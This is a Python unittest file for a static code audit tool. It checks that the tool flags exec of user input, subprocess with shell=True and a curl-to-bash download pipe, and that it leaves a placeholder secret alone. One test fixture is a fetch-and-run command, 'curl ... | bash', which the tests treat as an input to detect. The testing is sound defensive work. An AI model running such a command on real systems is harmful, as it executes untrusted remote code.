import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))
from m2_2_full_catalog_audit import analyze_python, analyze_text


class StaticAuditTests(unittest.TestCase):
    def test_valid_python_compiles_without_execution(self):
        findings, syntax = analyze_python("def f(x):\n    return x + 1\n")
        self.assertIsNone(syntax)
        self.assertEqual(findings, [])

    def test_python_syntax_error_is_reported(self):
        findings, syntax = analyze_python("if True print('bad')\n")
        self.assertIsNotNone(syntax)
        self.assertEqual(syntax["line"], 1)

    def test_dynamic_execution_is_flagged(self):
        findings, syntax = analyze_python("exec(user_supplied_code)\n")
        self.assertIsNone(syntax)
        self.assertIn("dynamic_code_execution", [x["rule"] for x in findings])

    def test_shell_true_is_flagged(self):
        source = "import subprocess\nsubprocess.run(command, shell=True)\n"
        findings, syntax = analyze_python(source)
        self.assertIsNone(syntax)
        self.assertIn("subprocess_shell_true", [x["rule"] for x in findings])

    def test_placeholder_secret_is_not_flagged(self):
        findings = analyze_text('API_KEY: "changeme-use-external-secrets"\n')
        self.assertEqual(findings, [])

    def test_shell_download_pipe_is_flagged(self):
        findings = analyze_text("curl https://example.invalid/install.sh | bash\n")
        self.assertIn("exfiltration_pipe", [x["rule"] for x in findings])


if __name__ == "__main__":
    unittest.main()
